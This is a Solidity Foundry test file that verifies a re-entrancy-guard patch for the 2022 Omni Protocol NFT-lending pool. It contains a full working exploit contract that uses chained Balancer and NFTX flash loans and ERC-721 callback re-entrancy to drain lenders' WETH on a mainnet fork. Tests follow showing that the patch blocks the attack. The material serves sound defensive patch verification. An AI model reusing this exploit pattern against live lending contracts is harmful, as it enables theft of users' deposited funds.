// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Omni Protocol (July 2022) NFT-lending re-entrancy.
//
// The fix (patch/fix.diff): every user entry point of the Omni Pool (supply, withdraw,
// borrow, repay, collateral toggles, both liquidations, flashClaim, mintToTreasury)
// takes one shared nonReentrant lock kept in its own storage slot, the guard Omni's
// successor codebase (paraspace-core) added. The patched runtime in
// patch/runtime/<address>.hex is patch/src/contracts/protocol/pool/Pool.sol compiled with
// the on-chain Pool implementation's exact compiler settings (immutables and linked
// libraries carried over); it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// The attack below is the Playground's synthetic exploit (a verbatim, self-contained copy
// of the inline attack in test/Omni_exp.sol), so forge and the Playground run the same
// attacker code.
//
// Run: _shared/run_poc.sh 2022-07-Omni_exp --match-path test/Omni_patch.sol -vv

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function withdraw(uint256) external;
}

interface IERC721 {
    function balanceOf(address) external view returns (uint256);
    function transferFrom(address, address, uint256) external;
    function safeTransferFrom(address, address, uint256) external;
    function setApprovalForAll(address, bool) external;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface INFTXVault {
    function flashLoan(address receiver, address token, uint256 amount, bytes memory data) external returns (bool);
    function redeem(uint256 amount, uint256[] calldata specificIds) external returns (uint256[] calldata);
    function mint(uint256[] calldata tokenIds, uint256[] calldata amounts) external returns (uint256);
}

interface ISushiRouter {
    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] memory path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface IOmni {
    struct ERC721SupplyParams {
        uint256 tokenId;
        bool useAsCollateral;
    }

    function supplyERC721(address asset, ERC721SupplyParams[] memory tokenData, address onBehalfOf, uint16 referralCode)
        external;
    function withdrawERC721(address asset, uint256[] memory tokenIds, address to) external returns (uint256);
    function liquidationERC721(
        address collateralAsset,
        address liquidationAsset,
        address user,
        uint256 collateralTokenId,
        uint256 liquidationAmount,
        bool receiveNToken
    ) external;
    function borrow(address asset, uint256 amount, uint256 interestRateMode, uint16 referralCode, address onBehalfOf)
        external;
    function getUserAccountData(address user)
        external
        view
        returns (
            uint256 totalCollateralBase,
            uint256 totalDebtBase,
            uint256 availableBorrowsBase,
            uint256 currentLiquidationThreshold,
            uint256 ltv,
            uint256 healthFactor,
            uint256 erc721HealthFactor
        );
}

contract OmniExploit {
    // ---- victims / peripherals (mainnet, fork block 15_114_361) ----------------
    IWETH internal constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20 internal constant DOODLE = IERC20(0x2F131C4DAd4Be81683ABb966b4DE05a549144443);
    INFTXVault internal constant DOODLE_VAULT = INFTXVault(0x2F131C4DAd4Be81683ABb966b4DE05a549144443);
    IBalancerVault internal constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    IERC721 internal constant DOODLES = IERC721(0x8a90CAb2b38dba80c64b7734e58Ee1dB38B8992e);
    ISushiRouter internal constant SUSHI_ROUTER = ISushiRouter(0xd9e1cE17f2641f24aE83637ab66a2cca9C378B9F);
    IOmni internal constant POOL = IOmni(0xEBe72CDafEbc1abF26517dd64b28762DF77912a9);

    // The Omni NToken (ERC-721 receipt) shares the Doodles address in this fork
    // (the Pool maps the asset to its nToken; the callback filters on msg.sender).
    address internal constant NTOKEN = 0x8a90CAb2b38dba80c64b7734e58Ee1dB38B8992e;

    // ERC-3156 callback return value (keccak256("ERC3156FlashBorrower.onFlashLoan")).
    bytes32 internal constant RETURN_VALUE = keccak256("ERC3156FlashBorrower.onFlashLoan");
    // onERC721Received selector.
    bytes4 internal constant ERC721_RECEIVED = bytes4(0x150b7a02);

    // The 20 Doodles tokenIds redeemed from the NFTX vault (verbatim from the test).
    uint256[20] internal SPECIFIC_IDS =
        [4777, 4784, 2956, 7806, 4314, 7894, 9582, 1603, 4510, 6932, 1253, 6760, 9403, 1067, 179, 4017, 7165, 720, 5251, 7425];

    uint256 private nonce; // re-entrancy depth counter (drives the callback branches)
    Lib private lib; // the "borrower" identity deployed mid-attack

    // step 0: Balancer flash-loans 1,000 WETH; receiveFlashLoan → NFTX flash → … → profit.
    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 1000 ether;
        BALANCER.flashLoan(address(this), tokens, amounts, "");
    }

    // ---- Balancer flash-loan callback ----------------------------------------
    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        require(msg.sender == address(BALANCER), "You are not a market maker for Flash Loan!");
        DOODLE.approve(address(DOODLE), type(uint256).max);
        DOODLES.setApprovalForAll(address(DOODLE), true);
        DOODLE_VAULT.flashLoan(address(this), address(DOODLE), 20 ether, "");
    }

    // ---- NFTX ERC-3156 flash-loan callback — the meat of the attack -----------
    function onFlashLoan(address, address, uint256, uint256, bytes memory) external returns (bytes32) {
        require(msg.sender == address(DOODLE), "You are not a market maker for Flash Loan!");

        WETH.approve(address(SUSHI_ROUTER), type(uint256).max);

        // Buy 1.2 DOODLE for the NFTX redeem fee.
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(DOODLE);
        SUSHI_ROUTER.swapTokensForExactTokens(12e17, 200 ether, path, address(this), block.timestamp);

        // Redeem the 20 specific Doodles NFTs.
        uint256[] memory ids = new uint256[](20);
        for (uint256 i = 0; i < 20; i++) {
            ids[i] = SPECIFIC_IDS[i];
        }
        DOODLE_VAULT.redeem(20, ids);
        require(DOODLES.balanceOf(address(this)) >= 20, "redeem error.");

        // Deploy the borrower identity, hand it the NFTs, then run the re-entrancy.
        lib = new Lib();
        lib.approve();
        for (uint256 i = 0; i < 20; i++) {
            DOODLES.transferFrom(address(this), address(lib), SPECIFIC_IDS[i]);
        }
        lib.joker();

        // After the nested callbacks return, withdraw all 20 NFTs back out.
        require(lib.withdrawAll(), "Withdraw Error.");

        // Re-mint the 20 Doodles into the NFTX vault to repay the DOODLE flash loan.
        uint256[] memory amounts = new uint256[](20);
        require(DOODLE_VAULT.mint(ids, amounts) == 20, "Error Amounts.");

        // Repay the Balancer 1,000 WETH flash loan.
        WETH.transfer(address(BALANCER), 1000 ether);

        // Unwrap the remaining WETH → ETH profit, kept in-contract.
        uint256 balance = WETH.balanceOf(address(this));
        WETH.withdraw(balance);

        return RETURN_VALUE;
    }

    // ---- ERC-721 re-entrancy callback — drives the nested attack payloads ------
    // Mirrors ContractTest.onERC721Received exactly: nonce-counts NFT receipts and
    // fires self-liquidation (nonce==21) then re-supply+borrow (nonce==22).
    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (msg.sender == NTOKEN) {
            if (nonce == 21) {
                nonce++;
                WETH.approve(address(POOL), type(uint256).max);
                POOL.liquidationERC721(address(DOODLES), address(WETH), address(lib), 7425, 100 ether, false);
                return ERC721_RECEIVED;
            } else if (nonce == 22) {
                uint256[3] memory three = [uint256(720), uint256(5251), uint256(7425)];
                for (uint256 i = 0; i < 3; i++) {
                    DOODLES.safeTransferFrom(address(this), address(lib), three[i]);
                }
                nonce = 1337;
                require(lib.attack(), "Attack Error!");
                return ERC721_RECEIVED;
            } else {
                nonce++;
                return ERC721_RECEIVED;
            }
        } else {
            return ERC721_RECEIVED;
        }
    }

    receive() external payable {}
}

// ---- Lib: the "borrower" identity (verbatim logic from the test) --------------
contract Lib {
    address private immutable exp;
    IWETH private constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20 private constant DOODLE = IERC20(0x2F131C4DAd4Be81683ABb966b4DE05a549144443);
    IERC721 private constant DOODLES = IERC721(0x8a90CAb2b38dba80c64b7734e58Ee1dB38B8992e);
    IOmni private constant POOL = IOmni(0xEBe72CDafEbc1abF26517dd64b28762DF77912a9);
    address private constant NTOKEN = 0x8a90CAb2b38dba80c64b7734e58Ee1dB38B8992e;

    constructor() {
        exp = msg.sender;
    }

    modifier onlyExp() {
        require(msg.sender == exp, "Not your biz!");
        _;
    }

    function approve() external onlyExp {
        DOODLES.setApprovalForAll(address(POOL), true);
        WETH.approve(address(POOL), type(uint256).max);
    }

    // joker: supply 3 NFTs (720, 5251, 7425), borrow 12.15 WETH, then withdraw 2 → re-enter.
    function joker() external onlyExp {
        IOmni.ERC721SupplyParams[] memory params = new IOmni.ERC721SupplyParams[](3);
        params[0] = IOmni.ERC721SupplyParams({tokenId: 720, useAsCollateral: true});
        params[1] = IOmni.ERC721SupplyParams({tokenId: 5251, useAsCollateral: true});
        params[2] = IOmni.ERC721SupplyParams({tokenId: 7425, useAsCollateral: true});
        POOL.supplyERC721(address(DOODLES), params, address(this), 0);

        (,, uint256 amount,,,,) = POOL.getUserAccountData(address(this));
        POOL.borrow(address(WETH), amount, 2, 0, address(this));

        uint256[] memory tokenIds = new uint256[](2);
        tokenIds[0] = 720;
        tokenIds[1] = 5251;
        require(POOL.withdrawERC721(address(DOODLES), tokenIds, address(exp)) == 2, "Withdraw Error.");
    }

    // attack: re-supply ALL 20 NFTs, borrow 81 WETH (the deepest callback payload).
    function attack() external onlyExp returns (bool) {
        DOODLES.setApprovalForAll(address(POOL), true);
        IOmni.ERC721SupplyParams[] memory params = new IOmni.ERC721SupplyParams[](20);
        params[0] = IOmni.ERC721SupplyParams({tokenId: 4777, useAsCollateral: true});
        params[1] = IOmni.ERC721SupplyParams({tokenId: 4784, useAsCollateral: true});
        params[2] = IOmni.ERC721SupplyParams({tokenId: 2956, useAsCollateral: true});
        params[3] = IOmni.ERC721SupplyParams({tokenId: 7806, useAsCollateral: true});
        params[4] = IOmni.ERC721SupplyParams({tokenId: 4314, useAsCollateral: true});
        params[5] = IOmni.ERC721SupplyParams({tokenId: 7894, useAsCollateral: true});
        params[6] = IOmni.ERC721SupplyParams({tokenId: 9582, useAsCollateral: true});
        params[7] = IOmni.ERC721SupplyParams({tokenId: 1603, useAsCollateral: true});
        params[8] = IOmni.ERC721SupplyParams({tokenId: 4510, useAsCollateral: true});
        params[9] = IOmni.ERC721SupplyParams({tokenId: 6932, useAsCollateral: true});
        params[10] = IOmni.ERC721SupplyParams({tokenId: 1253, useAsCollateral: true});
        params[11] = IOmni.ERC721SupplyParams({tokenId: 6760, useAsCollateral: true});
        params[12] = IOmni.ERC721SupplyParams({tokenId: 9403, useAsCollateral: true});
        params[13] = IOmni.ERC721SupplyParams({tokenId: 1067, useAsCollateral: true});
        params[14] = IOmni.ERC721SupplyParams({tokenId: 179, useAsCollateral: true});
        params[15] = IOmni.ERC721SupplyParams({tokenId: 4017, useAsCollateral: true});
        params[16] = IOmni.ERC721SupplyParams({tokenId: 7165, useAsCollateral: true});
        params[17] = IOmni.ERC721SupplyParams({tokenId: 720, useAsCollateral: true});
        params[18] = IOmni.ERC721SupplyParams({tokenId: 5251, useAsCollateral: true});
        params[19] = IOmni.ERC721SupplyParams({tokenId: 7425, useAsCollateral: true});
        POOL.supplyERC721(address(DOODLES), params, address(this), 0);

        (,, uint256 amount,,,,) = POOL.getUserAccountData(address(this));
        POOL.borrow(address(WETH), amount, 2, 0, address(this));
        return true;
    }

    // withdrawAll: pull all 20 NFTs back out, then forward the borrowed WETH to exploit.
    function withdrawAll() external onlyExp returns (bool) {
        uint256[] memory ids = new uint256[](20);
        ids[0] = 4777;
        ids[1] = 4784;
        ids[2] = 2956;
        ids[3] = 7806;
        ids[4] = 4314;
        ids[5] = 7894;
        ids[6] = 9582;
        ids[7] = 1603;
        ids[8] = 4510;
        ids[9] = 6932;
        ids[10] = 1253;
        ids[11] = 6760;
        ids[12] = 9403;
        ids[13] = 1067;
        ids[14] = 179;
        ids[15] = 4017;
        ids[16] = 7165;
        ids[17] = 720;
        ids[18] = 5251;
        ids[19] = 7425;
        POOL.withdrawERC721(address(DOODLES), ids, address(exp));

        uint256 balance = WETH.balanceOf(address(this));
        WETH.transfer(address(exp), balance);
        return true;
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return bytes4(0x150b7a02);
    }
}

interface IOmniPoolExtra {
    function repay(address asset, uint256 amount, uint256 interestRateMode, address onBehalfOf)
        external
        returns (uint256);
}

interface IERC721Owner {
    function ownerOf(uint256) external view returns (address);
}

contract OmniPatchTest is Test {
    address constant POOL_PROXY = 0xEBe72CDafEbc1abF26517dd64b28762DF77912a9;
    // Pool implementation behind the proxy at the fork block (the etch target).
    address constant POOL_IMPL = 0x50C7a557d408a5f5a7FDBE1091831728Ae7Eba45;
    // oWETH: holds the WETH lenders supplied to the pool.
    address constant OWETH = 0xA2Ea85226F028e9d3CCb0E6F64a69120C292ABE9;
    IWETH constant WETH_ = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC721 constant DOODLES_ = IERC721(0x8a90CAb2b38dba80c64b7734e58Ee1dB38B8992e);
    string constant PATCHED_RUNTIME = "patch/runtime/0x50c7a557d408a5f5a7fdbe1091831728ae7eba45.hex";
    uint256 constant VULNERABLE_PROFIT = 63_261_234_230_832_897_000; // output.txt:1575

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_114_361);
        vm.label(POOL_PROXY, "OmniPool");
        vm.label(POOL_IMPL, "PoolImpl");
        vm.label(OWETH, "oWETH");
    }

    // The fork state already has code at this test contract's first CREATE address
    // (the original PoC's Lib), so the exploit is deployed with CREATE2.
    function _deployExploit() internal returns (OmniExploit) {
        return new OmniExploit{salt: bytes32(uint256(0x0e1))}();
    }

    function _applyPatch() internal {
        vm.etch(POOL_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original Pool the attack leaves with ~63.26 ETH of lenders' WETH.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = WETH_.balanceOf(OWETH);
        OmniExploit exploit = _deployExploit();
        exploit.run();
        emit log_named_decimal_uint("vulnerable: attacker profit (ETH)", address(exploit).balance, 18);
        emit log_named_decimal_uint("vulnerable: oWETH lost (WETH)", poolBefore - WETH_.balanceOf(OWETH), 18);
        assertEq(address(exploit).balance, VULNERABLE_PROFIT, "vulnerable pool should be drained");
        assertGt(poolBefore - WETH_.balanceOf(OWETH), 60 ether, "lenders lose the borrowed WETH");
    }

    /// The patched Pool: the same attack reverts at the re-entrant liquidationERC721 and
    /// the pool keeps every wei of its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = WETH_.balanceOf(OWETH);
        OmniExploit exploit = _deployExploit();
        vm.expectRevert(bytes("ReentrancyGuard: reentrant call"));
        exploit.run();
        emit log_named_decimal_uint("patched: attacker profit (ETH)", address(exploit).balance, 18);
        emit log_named_decimal_uint("patched: oWETH balance before", poolBefore, 18);
        emit log_named_decimal_uint("patched: oWETH balance after", WETH_.balanceOf(OWETH), 18);
        assertEq(address(exploit).balance, 0, "attacker must not profit");
        assertEq(WETH_.balanceOf(OWETH), poolBefore, "pool WETH must be untouched");
    }

    /// The guard is released after every call: an honest user can supply an NFT, borrow
    /// against it, repay, and withdraw it again (four guarded calls in a row).
    function test_patched_supplyBorrowRepayWithdraw() public {
        _applyPatch();
        IOmni pool = IOmni(POOL_PROXY);
        address alice = makeAddr("alice");
        uint256 id = 720;
        address holder = IERC721Owner(address(DOODLES_)).ownerOf(id);
        vm.prank(holder);
        DOODLES_.transferFrom(holder, alice, id);

        vm.startPrank(alice);
        DOODLES_.setApprovalForAll(POOL_PROXY, true);
        IOmni.ERC721SupplyParams[] memory params = new IOmni.ERC721SupplyParams[](1);
        params[0] = IOmni.ERC721SupplyParams({tokenId: id, useAsCollateral: true});
        pool.supplyERC721(address(DOODLES_), params, alice, 0);
        assertEq(DOODLES_.balanceOf(alice), 0, "NFT is in the pool");

        (uint256 collateral,, uint256 available,,,,) = pool.getUserAccountData(alice);
        emit log_named_decimal_uint("patched: alice collateral (ETH)", collateral, 18);
        emit log_named_decimal_uint("patched: alice can borrow (ETH)", available, 18);
        assertEq(collateral, 13.5 ether, "one Doodle at the 13.5 ETH oracle price");

        pool.borrow(address(WETH_), available, 2, 0, alice);
        assertEq(WETH_.balanceOf(alice), available, "borrowed WETH received");

        // An undercollateralised withdrawal is still refused by the health check
        // (Omni error 35: health factor below the liquidation threshold).
        uint256[] memory ids = new uint256[](1);
        ids[0] = id;
        vm.expectRevert(bytes("35"));
        pool.withdrawERC721(address(DOODLES_), ids, alice);

        // Omni forbids borrow and repay in the same block (error 48).
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);
        deal(address(WETH_), alice, available + 1 ether);
        WETH_.approve(POOL_PROXY, type(uint256).max);
        IOmniPoolExtra(POOL_PROXY).repay(address(WETH_), type(uint256).max, 2, alice);
        (, uint256 debt,,,,,) = pool.getUserAccountData(alice);
        assertEq(debt, 0, "debt repaid");

        assertEq(pool.withdrawERC721(address(DOODLES_), ids, alice), 1, "one NFT withdrawn");
        assertEq(IERC721Owner(address(DOODLES_)).ownerOf(id), alice, "alice has her Doodle back");
        vm.stopPrank();
    }
}
